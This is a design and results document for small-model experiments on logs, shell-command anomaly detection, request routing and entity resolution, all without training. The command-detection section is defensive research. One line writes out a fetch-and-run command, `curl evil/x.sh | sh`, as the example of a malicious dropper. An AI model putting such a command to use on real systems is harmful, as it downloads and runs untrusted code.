# edgeLMs — PRD

**One-liner:** A set of throwaway-quality proof-of-concepts that validate what
small, local models can do on endpoint data **without training a thing** — so I
build an intuition for where local-first intelligence earns its keep before
committing to any one bet.

| | |
|---|---|
| **Status** | Exploration COMPLETE — all 4 POCs measured on real data (see §4.5 Synthesis) |
| **Date** | 2026-07-06 (updated 2026-07-08) |
| **Owner** | hamr |
| **Companion** | `hamr0/LOCAL_INTELLIGENCE.md` (the concepts reference this repo exercises) |

---

## 1. Why

Two beliefs, established before writing a line of code:

1. **Compute is not the moat.** Fine-tuning a small model is cheap (a free Colab
   T4, an hour). Pretraining from scratch is the expensive thing you *download*,
   never do. So "can I build my own model?" is rarely the real question.
2. **The moat is data + "local has to win."** The interesting endpoint tasks are
   the ones where a general cloud API is a *bad* fit — too high-volume, too
   latency-bound, or too sensitive to leave the device. This is the
   "capability without custody" through-line.

Before investing in *any* fine-tune, the cheapest experiment is to see how far
**zero training** goes — one pretrained embedder, used four different ways. This
repo is that experiment.

## 2. Goals & non-goals

**Goals**
- Get a hands-on feel for local model behavior with **quick, runnable POCs**.
- Prove the core architectural idea: **one shared, frozen model → many jobs**,
  with per-task logic as cheap *data*, not trained weights.
- Demonstrate **per-system adaptation** (anomaly "normal" differs per system)
  without retraining — the hard part of anomaly detection.
- Produce a portfolio-legible artifact of local-first product thinking.

**Non-goals (for this repo)**
- No production hardening, no serving, no UI.
- **No fine-tuning yet** — this is deliberately Rung 0 (see §3). Fine-tuning is
  the *next* repo, once a POC proves it's worth the labels.
- No proprietary/signaling data — everything runs on synthetic or public inputs.

## 3. The "how much training" ladder

Every POC here sits on **Rung 0**. Naming the ladder is half the point:

- **Rung 0 — no training.** Use a pretrained model exactly as it ships (or no
  model — regex/rules). Build the plumbing, not the model. *This repo.*
- **Rung 1 — fine-tune.** Show a pretrained model your labeled examples so it
  specializes. Cheap (Colab-hour). The *next* step, only where Rung 0 falls short.
- **Rung 2 — from scratch.** Thousands of GPU-hours. Never needed here.

## 4. The POCs

All four share **one frozen embedder** (`all-MiniLM-L6-v2` via transformers.js).
No task trains anything.

### 4.1 Log / telemetry anomaly — *the flagship*
- **What:** Flag log lines that depart from **this system's own normal**.
- **Rung-0 method:** Embed a system's baseline lines → for a new line, measure
  distance to its *k* nearest baseline vectors → flag if beyond an
  **adaptive band** (mean + 2σ of the baseline's own self-distances).
- **The hard part it proves:** *per-system variation.* The same line
  ("nightly batch started") reads **normal on System A, anomalous on System B**,
  purely from each system's baseline — no rules, no retraining. Shared method,
  per-system baseline (data, not a model).
- **Learn:** Does an off-the-shelf embedder separate "normal" from "novel" well
  enough to be useful with zero labels?

- **RESULT — measured 2026-07-06 (Experiment #1, real Loghub data). BANKED — do not re-run.**
  - **Structured logs (BGL, 143 anomalies/2000, labeled): the dumb rule wins.**
    A "unseen-template" regex rule hits F1 **0.71** (100% recall); the embedder
    only F1 **0.36** (ROC-AUC 0.94 but PR-AUC 0.51; 14.4% false positives @ 90%
    recall). For structured logs the model is the **wrong, costlier tool** —
    rules-first, per the escalation ladder. Cost ~18ms/line.
  - **Messy free-text logs (Mac, 354 shapes/2000, NO labels): the rule collapses,
    the model stays calm.** The template rule cries wolf on **23%** of *normal*
    lines (vs 8% on structured) → unusable. The embedder false-alarms on only
    **2.3%** — ~10× calmer. This proves **calm, not catching** (no labels to score
    catches against).
  - **Semantic grouping was weak (1.7%)** and mostly near-duplicates differing by a
    number (`DND Enabled: YES ↔ NO`). The model tolerates value-variation; it did
    **not** surface rich "different words, same meaning" clusters.
  - **Verdict:** logs are **rules-first**. The model's log niche is **real but
    narrow** (messy/free-text where rules collapse) and **still unproven on
    catching** — needs one *labeled messy-anomaly* test before betting on it.

- **DO NOT REPEAT — settled dead-ends (so a future session doesn't burn time):**
  - ✅ **The same-size model swap was TESTED (2026-07-06) — data ceiling CONFIRMED.**
    Swapped MiniLM → `bge-small-en-v1.5` (strictly stronger, same ~30M size) on the
    *same* Mac log, same metric. Grouping moved only **1.7% → 3.3%** (a +1.6pt bump,
    under the pre-registered **>5%** bar) and the new pairs were *noisier*, not richer
    (e.g. it matched a calendar-sync line to a software-update line at 0.90 — spurious).
    Decisive tell: **median nearest-neighbor similarity = 1.00 for BOTH models** — for
    ≥half the lines a near-identical twin already exists in the corpus, so there is
    little true synonymy for *any* model to cluster. **Conclusion: the weak grouping
    was the DATA, not the model.** Reproduce via `EDGELMS_MODEL=Xenova/bge-small-en-v1.5
    node experiments/01-log-anomaly/run-messy.js`.
  - ❌ **Do NOT try yet another same-size model** (`gte-small`, `e5-small-v2`, …) on
    this corpus expecting richer grouping — the ceiling is the data, not the weights.
    (Aside: bge was even *calmer* — 0.2% vs 2.3% FP — but "calm" still isn't "catching".)
  - ❌ **Don't pay to download a ~1GB labeled messy-log set now** to measure catching —
    premature for a tier we've already shown is rules-first. Revisit only if logs
    become the chosen wedge.

### 4.2 Command anomaly
- **What:** Score a process/command-line as **benign vs suspicious**.
- **Rung-0 method:** A handful of labeled example commands per class → centroid
  each → classify a new command by nearest centroid + margin (confidence). No
  training; the "labels" are just a dozen strings.
- **Learn:** How far does nearest-prototype classification get before real
  fine-tuning (Rung 1) is warranted?

- **RESULT — measured 2026-07-07 (Experiment #2 + #2b, real data). BANKED.**
  Real corpora (`experiments/02-command-anomaly/`, data gitignored, `get-data.sh`
  refetches): **benign** = NL2Bash 10.6k dev one-liners; **honeypot** = 101 real
  Cowrie SSH-attacker commands; **curated** = 46 published reverse-shells
  (InternalAllTheThings); **hard-negatives** = 25 real installers/admin ops that
  *look* scary but are benign (committed control). Method: a dozen example
  commands/class → centroids → `margin = cos(susp) − cos(benign)`; threshold-free
  ROC/PR-AUC + operating point at margin>0; rival = a fair keyword blocklist;
  a **hard-negative gate** so a token-matcher can't win by matching scary words.
  - **#2 — prototypes = reverse-shells only. Pre-registered FAIL, but diagnostic.**
    Separation is *strong* (ROC-AUC **0.998** curated, **0.881** cross-distribution
    honeypot) and at equal false-alarm budget it **beats the regex** on reverse-shell
    variants (**90% vs 55%** recall @1.4% FP — catches keyword-free payloads a regex
    misses). BUT at its natural threshold it flags **11% of benign**, loses F1 to the
    blocklist, and flags **92% of legit installers** (worse than the regex).
  - **#2b — the cheap fix FIRST (Exp-#1 discipline).** Add 6 real dropper examples to
    the suspicious prototypes (still zero-training). Honeypot recall @equal-FP jumps
    **7% → 48%** ⇒ **the cross-family miss was LABELS, not a training need — the
    pre-registered "wants Rung-1" was wrong.** But hard-negative flags move **92% → 96%**
    (unmoved) ⇒ installer-vs-dropper is an **input ceiling**: `curl sh.rustup.rs | sh`
    and `curl evil/x.sh | sh` are the *same command*; the deciding info (URL reputation)
    isn't in the text, so no labels and no fine-tune on command-text can fix it.
  - **FP decomposition (`analyze-fp.js`) — where the over-reporting really comes from.**
    Of the 11% benign false positives, only **21% reach a remote endpoint** (a "URL-LLM"
    could adjudicate); the other **79% have no network excuse — an 8.7%-of-benign residual
    a URL stage can't touch.** 90% of that residual is **pure vocabulary noise**
    (`alias foo="printf"`, `file /bin/bash`, `mktemp -d`, `python -m json.tool`) flagged
    only because it shares tokens (`bash`/`sh`/`python`/`eval`/backticks/`.sh`) with the
    malicious examples. The frozen embedder conflates *"mentions a shell"* with *"is an attack."*
  - **Verdict: router-not-blocker.** Per-command intent is underdetermined, so this can't
    safely *block*; its honest home is a **recall-first escalation signal** (catch novel
    payloads a regex misses, escalate the ambiguous ones). The problem relocated three times:
    (#2) looks like a fine-tune need → (#2b) no, that was labels; the trap is *input* →
    (FP-decomp) the *bulk* of the noise is neither — it's *representation*.

- **DO NOT REPEAT — settled (so a future session doesn't burn time):**
  - ❌ **Don't reach for a Rung-1 fine-tune to fix cross-family generalization** — #2b showed
    broader *labels* (still Rung 0) fix that cheaply. That is NOT the reason to fine-tune.
  - ❌ **Don't bank on a downstream "URL-LLM" to fix the false-positive spam** — measured, it
    addresses only ~21% of the false alarms; 79% (8.7% of benign) has no URL to check.
  - ✅ **The one genuinely-motivated Rung-1 case here is REPRESENTATION:** teach the model that
    shell-vocabulary ≠ malicious intent, to kill the ~8.7% vocabulary-driven benign FPs. Neither
    better labels nor a URL stage can. Revisit only if command-anomaly becomes the chosen wedge.
  - Repro: `experiments/02-command-anomaly/{get-data.sh, run.js, run-2b.js, analyze-fp.js}`.

### 4.3 The router
- **What:** Triage a request: **handle locally (cheap) vs escalate to a frontier
  API (expensive)**.
- **Rung-0 method:** Same nearest-prototype mechanism as 4.2, relabeled
  `local` vs `cloud`. Reusing the exact code is the point — *one embedder,
  swapped prototypes, new job.*
- **Learn:** Can a tiny local classifier be the cost-control linchpin of a
  local-first stack?

- **RESULT — measured 2026-07-08 (Experiment #3 + #3b, real RouterBench data). BANKED.**
  Data (`experiments/03-router/`, gitignored, `get-data.sh` refetches): RouterBench per-query
  correctness for 11 LLMs. Honest label (real outcomes, not authored): **escalate ⇔ the SMALL
  model (Mistral-7B) got it wrong** (base rate **70%**); large = GPT-4. Method: nearest-prototype
  margin on the **query-text** embedding; threshold-free ROC/PR-AUC vs a prompt-**length** rival
  and an always-escalate floor.
  - **#3 — FAIL. Query-text difficulty is not embeddable at Rung 0.** Embedder **ROC-AUC 0.545**
    (≈ coin flip). It clears the length rival (0.487) but misses the "senses difficulty" bar
    (≥0.60). Its PR-AUC 0.738 is a **mirage** — barely above the 0.712 always-escalate floor.
  - **#3b — CONFIRMED the edge was genre, not difficulty.** Within a *single* benchmark (genre
    held constant) the embedder is flat random: **grade-school-math 0.516, hellaswag 0.514**. On
    GSM the dumb **length heuristic (0.574) even beats the embedder (0.516)**.
  - **Verdict: the first clean "genuinely wants Rung 1" result — no cheap escape.** Unlike #2
    (labels fixed it) or #4 (a reframe fixed it), there is no Rung-0 rescue: difficulty is a
    **prediction about a future model's behavior**, not a property of the query's *meaning*, so
    a frozen *meaning* embedding cannot see it. This reproduces, from the Rung-0 side, why the
    routers that actually work (RouteLLM, RouterBench's own) are **trained**.
  - Repro: `experiments/03-router/{get-data.sh, run.js, run-3b.js}`.

### 4.4 Structured-data entity resolution
- **What:** "Are these two records the **same real-world thing**?"
- **Rung-0 method:** Embed both records → cosine similarity → threshold.
- **Learn:** How much messy-tabular matching comes free from a text embedder?

- **RESULT — measured 2026-07-07 (Experiment #4 + #4b, real ER-Magellan/Leipzig data). BANKED.**
  Data (`experiments/04-entity-resolution/`, gitignored, `get-data.sh` refetches): pre-blocked
  labeled pairs (ditto mirror) for *matching*; full Amazon-Google tables (1363×3226) for *blocking*.
  - **#4 — MATCHING (cosine + one threshold vs token-Jaccard rival, threshold-free AUC +
    valid-tuned F1). Weak, and it splits by data kind — as predicted.**
    **Structured (Amazon-Google): the cheap rival WINS** (Jaccard PR-AUC **0.496** vs cosine
    **0.475**; F1 0.497 vs 0.458) — echoes §4.1 "string/rules win on structured."
    **Textual (Abt-Buy): the embedder wins, but barely** (PR-AUC **0.318** vs 0.301).
    Both are **weak in absolute terms** (best F1 ~0.50; *trained* SOTA is 85–95% here).
    **Root cause:** semantic similarity ≈ *same category*, not *same instance* — the hard
    negatives (two different Sony/Microsoft products) embed **close**, so cosine blurs exactly
    the near-duplicates ER must separate. The deciding token (a model number/spec) is
    low-salience in a meaning embedding. (Structural echo of §4.2: the discriminating signal
    isn't what the embedding emphasizes.)
  - **#4b — BLOCKING (recall@k over the full 4.4M cross-product). The embedder is STRONG,
    and this is the real niche.** Cosine recall **@10 = 90.7%**, **@20 = 94.1%** (a **161×**
    reduction: 3226 candidates → 20), **@50 = 97.0%** — beating Jaccard by 20–30 pts at every k
    (@20: 94.1% vs 67.5%).
  - **Verdict: weak MATCHER, strong BLOCKER.** The *same* property that sinks matching
    (near-duplicates embed close) *powers* blocking (the true match is always in the top-k, even
    when decoys crowd rank-1 — and blocking only needs "in top-k," not "#1"). The niche is
    **cheap high-recall candidate generation → hand ~20 survivors to a precise layer** (rules /
    trained matcher / LLM). Local narrows, exact-and-expensive finishes — the ladder as designed.
  - Repro: `experiments/04-entity-resolution/{get-data.sh, run.js, run-4b.js}`.

### 4.5 Synthesis — where Rung 0 earns its keep (all four, measured)

All four POCs are now closed on real, public data with pre-registered fail conditions. One
line predicts every result:

> **The frozen embedder is strong at *similarity / recall* jobs and weak at *judgment* jobs.**
> It wins when the task is *"find the thing that's close"*; it loses when the task is *"make a
> decision the query's meaning doesn't contain."*

| POC | Task type | Rung-0 verdict | Why |
|---|---|---|---|
| #4 entity-res **blocking** | similarity / recall | **WINS** — 94% recall@20, 161× reduction | true match is always *close*; "in top-k" is enough |
| #2 command **catching** | similarity / recall | **WINS vs regex** — 90% vs 55% @equal-FP on keyword-free reverse-shells | a novel attack still *resembles* known attacks |
| #1 log (messy free-text) | similarity / recall | partial — *calm*, unproven on catching | rules collapse on free-text; model at least stays quiet |
| #1 log (structured) | judgment (novelty) | **LOSES** to a regex | an unseen-template *rule* already owns it |
| #4 entity-res **matching** | judgment (identity) | **LOSES / weak** | *same category* ≠ *same instance*; near-dupes blur |
| #2 command **blocking** | judgment (intent) | **LOSES** — 96% installer FPs | intent lives in the URL, not the command text |
| #3 router | judgment (future difficulty) | **FAILS** — AUC 0.545→~0.51 | difficulty isn't in the query's *meaning* at all |

**The product read.** The small local model's honest role is a **recall-first narrower / router**,
not a precise decider: it cheaply proposes ("these ~20 records might match", "this command looks
like an attack") and escalates the *judgment* to a precise layer (a rule, a trained model, an LLM,
a human). That is exactly the escalation ladder in §1 — and the measurements say the embedder sits
on its **recall** rungs, never the final-decision rung.

**When Rung 1 (fine-tune) is actually warranted:** only where the signal is real but *not* about
surface meaning — **#3 router** is the clean case (difficulty must be *learned* from outcome
labels; RouteLLM does exactly this). #2's *representation* gap (shell-vocab ≠ malicious) is a
weaker secondary candidate. Everything else is either Rung-0-sufficient (blocking, catching) or a
job for rules (structured) — **no fine-tune needed**. That is the deliverable this repo set out to
produce: a measured map of where zero-training is enough.

## 5. Architecture

```
             ┌─────────────────────────────┐
             │  one frozen embedder         │   ← trained once (downloaded),
             │  all-MiniLM-L6-v2            │     never trained by us
             └──────────────┬──────────────┘
                            │ embed(text) → vector
   ┌───────────┬───────────┼───────────┬────────────────┐
   ▼           ▼           ▼           ▼                 ▼
 log         command      router     entity-res     (future jobs)
 anomaly     anomaly
 per-system  labeled      labeled    cosine
 baseline    prototypes   prototypes threshold
 (data)      (data)       (data)     (data)
```

The intelligence is **shared and frozen**; each job's "knowledge" is cheap
per-task **data** (a baseline, a dozen examples, a threshold) that costs nothing
to create or change. This is the property that makes N systems / N jobs scale
without N trained models.

## 6. Stack

- **Node + transformers.js** (`@huggingface/transformers`), in-process, `npm
  install` and done. Chosen to match the `LOCAL_INTELLIGENCE.md` local-first JS
  thesis and the eventual shippable target.
- Model runs on CPU, milliseconds per line after a one-time model download.
- *Alternative considered:* Python (sklearn IsolationForest, GLiNER) is lower
  friction for ML tinkering, but diverges from the Node-first target. Revisit
  only if a POC needs a tool Node lacks.

## 7. Success = what I learn (not KPIs)

This is a learning exercise; "done" means each POC answers its question:

- [x] **Log anomaly: DONE (2026-07-06).** Rules win on structured logs; model's
      only niche is messy free-text, where it's *calm but not yet proven to catch*.
      Rules-first verdict banked. (See §4.1 RESULT.)
- [x] **Command anomaly: DONE (2026-07-07).** Strong separation, but per-command
      intent is underdetermined → **router-not-blocker**. Cross-family miss was
      *labels* (cheap), not training; the residual spam is *representation*. (See §4.2 RESULT.)
- [x] **Entity resolution: DONE (2026-07-07).** Weak zero-training *matcher* (loses to
      Jaccard on structured, barely wins on textual) but a **strong *blocker*** (94% recall@20,
      161× reduction). Niche = high-recall candidate generation, not final matching. (See §4.4 RESULT.)
- [x] **Router: DONE (2026-07-08).** FAIL at Rung 0 — query-text difficulty is not embeddable
      (AUC 0.545 overall, ~0.51 within-genre; #3b confirms the edge was task-genre). The one clean
      "genuinely wants Rung 1" result. (See §4.3 RESULT.)
- [x] **Overall: DONE (2026-07-08).** Measured map banked in **§4.5 Synthesis**: the embedder wins
      *similarity/recall* jobs (blocking, catching), loses *judgment* jobs (identity, intent,
      difficulty, structured novelty). Rung 1 warranted only for #3 (router). Rung 0 is the
      recall-first narrower, never the final decider.

## 8. Open questions / next

- ~~Which POC most *wants* to graduate to Rung 1? (Command anomaly is the likely
  candidate — "suspicious" is subtle and label-driven.)~~ **ANSWERED (§4.2):** command
  anomaly's Rung-1 case is **representation** (shell-vocabulary ≠ malicious), NOT labels
  (those are a cheap Rung-0 fix) and NOT the URL trap (an input problem). Only worth the
  fine-tune if command-anomaly becomes the wedge.
- ~~Log anomaly: templating before embeddings — does the cheap layer cover most
  of the value?~~ **ANSWERED (§4.1):** yes on structured logs (rule beats model);
  the cheap layer is enough there. Model only earns its place on messy free-text.
- **Router (§4.3) is the standout Rung-1 candidate** — measured FAIL at Rung 0 (difficulty not
  embeddable). The next repo: fine-tune a router on RouterBench-style outcome labels (à la
  RouteLLM) and see if it clears a usable bar. This is the one POC where a fine-tune is clearly
  motivated by evidence.
- Underexplored on the *catching* side: log anomaly (§4.1) is proven *calm* but not proven to
  *catch* on messy free-text — wants one labeled messy-anomaly set before betting.
- Datasets for the eventual fine-tune: RouterBench / Chatbot-Arena preference data (router),
  `ai4privacy` (PII), public malicious-command corpora, public log-anomaly sets (HDFS, BGL).
